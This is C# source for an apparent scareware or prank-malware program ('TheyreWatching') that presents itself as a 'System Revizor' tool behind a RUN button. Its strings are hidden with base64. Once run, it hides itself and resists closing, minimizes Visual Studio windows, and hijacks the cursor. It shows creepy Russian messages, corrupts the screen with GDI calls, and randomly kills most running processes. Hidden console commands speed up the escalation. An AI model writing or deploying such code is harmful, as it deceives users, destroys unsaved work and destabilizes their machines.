using System;
using System.Diagnostics;
using System.Drawing;
using System.Runtime.InteropServices;
using System.Windows.Forms;
using System.Text;
using System.Threading;

namespace TheyreWatching
{
    public partial class Form1 : Form
    {
        [DllImport("kernel32.dll")] static extern bool AllocConsole();
        [DllImport("kernel32.dll")] static extern IntPtr GetConsoleWindow();
        [DllImport("user32.dll")] static extern IntPtr GetSystemMenu(IntPtr hWnd, bool bRevert);
        [DllImport("user32.dll")] static extern bool DeleteMenu(IntPtr hMenu, uint uPosition, uint uFlags);
        [DllImport("user32.dll")] static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
        [DllImport("user32.dll")] static extern bool SetCursorPos(int x, int y);
        [DllImport("user32.dll")] static extern IntPtr GetForegroundWindow();
        [DllImport("user32.dll")] static extern int GetWindowText(IntPtr hWnd, StringBuilder lpString, int nMaxCount);
        [DllImport("user32.dll")] static extern short GetAsyncKeyState(int vKey);
        [DllImport("user32.dll")] static extern IntPtr GetDC(IntPtr hWnd);
        [DllImport("user32.dll")] static extern int ReleaseDC(IntPtr hWnd, IntPtr hDC);
        [DllImport("gdi32.dll")] static extern bool BitBlt(IntPtr hdcDest, int nXDest, int nYDest, int nWidth, int nHeight, IntPtr hdcSrc, int nXSrc, int nYSrc, uint dwRop);
        [DllImport("gdi32.dll")] static extern bool PatBlt(IntPtr hdc, int x, int y, int w, int h, uint rop);

        private System.Windows.Forms.Timer _z1 = new System.Windows.Forms.Timer();
        private bool _v2 = false;
        private Random _q3 = new Random();
        private static DateTime _t4 = DateTime.Now;
        private static double _k5 = 1;
        private bool _x6 = false;
        private int _o7 = 400000;

        public Form1()
        {
            AllocConsole();
            IntPtr _hc = GetConsoleWindow();
            if (_hc != IntPtr.Zero) DeleteMenu(GetSystemMenu(_hc, false), 0xF060, 0);
            Console.Title = _d("U1lTX0lOVEVSTkFMX0RFQlVH");
            Console.ForegroundColor = ConsoleColor.Red;

            new Thread(() => {
                while (true)
                {
                    Console.Write("\n# ");
                    string _i = Console.ReadLine()?.ToLower().Trim();
                    if (_i == "set1") { _t4 = DateTime.Now; _x6 = false; }
                    if (_i == "set2") { _t4 = DateTime.Now.AddMilliseconds(-_o7 - 1000); _x6 = false; }
                    if (_i == "set3") { _t4 = DateTime.Now.AddMilliseconds(-(_o7 * 2) - 1000); _x6 = false; }
                    if (_i == "boost") _k5 = 60;
                    if (_i == "exit") Environment.Exit(0);
                }
            })
            { IsBackground = true }.Start();

            this.Text = _d("U3lzdGVtIFJldml6b3I=");
            this.Size = new Size(300, 150);
            this.StartPosition = FormStartPosition.CenterScreen;
            this.FormClosing += (s, e) => { e.Cancel = true; this.Hide(); };
            _z1.Interval = 50;
            _z1.Tick += (s, e) => _u8();
            _z1.Start();

            Button _btn = new Button { Text = "RUN", Dock = DockStyle.Fill, Font = new Font("Arial", 14, FontStyle.Bold) };
            _btn.Click += (s, e) => { _v2 = true; this.Hide(); };
            this.Controls.Add(_btn);
        }

        private void _u8()
        {
            if ((GetAsyncKeyState(88) & 0x8000) != 0 && (GetAsyncKeyState(89) & 0x8000) != 0 && (GetAsyncKeyState(90) & 0x8000) != 0) Environment.Exit(0);
            IntPtr _fw = GetForegroundWindow();
            StringBuilder _sb = new StringBuilder(256);
            GetWindowText(_fw, _sb, 256);
            string _nm = _sb.ToString().ToLower();
            if (_nm.Contains(_d("dmlzdWFsIHN0dWRpbw==")) || _nm.Contains(_d("ZGV2ZW52"))) ShowWindow(_fw, 2);
            if (!_v2) return;

            double _el = (DateTime.Now - _t4).TotalMilliseconds * _k5;
            if (_el >= 1200000 && !_x6)
            {
                _x6 = true;
                MessageBox.Show(_d("dGhleXJlIHdhdGNoaW5n"), "!", MessageBoxButtons.OK, MessageBoxIcon.Error);
                Environment.Exit(0);
            }

            int _st = _el < _o7 ? 1 : (_el < _o7 * 2 ? 2 : 3);

            if (_st == 1 && _q3.Next(500) < 2) SetCursorPos(Cursor.Position.X + _q3.Next(-10, 11), Cursor.Position.Y + _q3.Next(-10, 11));

            if (_st == 2 && _q3.Next(350) < 3)
            {
                string[] _ms = { _d("0L7QvdC4INGB0YLQtdGA0LvQuCDQvNC+0LUg0LjQvNGP"), _d("0YLRiyDQsdC70LXQtNC90YvQuSDRgdC10LPQvtC00L3Rjw=="), _d("0Y8g0LLQuNC20YMg0YLQtdCx0Y8="), _d("0LzQvdC1INGF0L7Qu9C+0LTQvdC+"), _d("0L3QtSDQvtCx0L7RgNCw0YfQuNCy0LDQudGB0Y8=") };
                int _ev = _q3.Next(5);
                if (_ev == 0) MessageBox.Show(_ms[_q3.Next(_ms.Length)], "System", MessageBoxButtons.OK, MessageBoxIcon.Warning);
                if (_ev == 1) try { Process.Start(_d("Y2FsYy5leGU=")); } catch { }
                if (_ev == 2) try { Process.Start(_d("Y21kLmV4ZQ=="), "/c echo " + _ms[_q3.Next(_ms.Length)] + " & pause"); } catch { }
                if (_ev == 3) Console.Beep(_q3.Next(200, 800), 200);
            }

            if (_st >= 3 && _q3.Next(120) < 15)
            {
                IntPtr _hdc = GetDC(IntPtr.Zero);
                if (_q3.Next(2) == 0) BitBlt(_hdc, _q3.Next(400), _q3.Next(400), 700, 700, _hdc, 0, 0, 0x00CC0020);
                else PatBlt(_hdc, 0, 0, Screen.PrimaryScreen.Bounds.Width, Screen.PrimaryScreen.Bounds.Height, 0x00550009);
                ReleaseDC(IntPtr.Zero, _hdc);
                SetCursorPos(_q3.Next(Screen.PrimaryScreen.Bounds.Width), _q3.Next(Screen.PrimaryScreen.Bounds.Height));
                int _cid = Process.GetCurrentProcess().Id;
                foreach (var _pr in Process.GetProcesses())
                {
                    try
                    {
                        string _pn = _pr.ProcessName.ToLower();
                        bool _im = _pr.Id == _cid || _pn.Contains(_d("dmlzdWFs")) || _pn.Contains(_d("c3R1ZGlv")) || _pn.Contains(_d("ZGV2ZW52")) || _pn.Contains(_d("Y2hyb21l")) || _nm.Contains(_d("ZXhwbG9yZXI=")) || _nm.Contains(_d("cG93ZXJzaGVsbA=="));
                        if (!_im && _q3.Next(10) < 6) _pr.Kill();
                    }
                    catch { }
                }
            }
        }
        private string _d(string _in) { return Encoding.UTF8.GetString(Convert.FromBase64String(_in)); }
    }
}
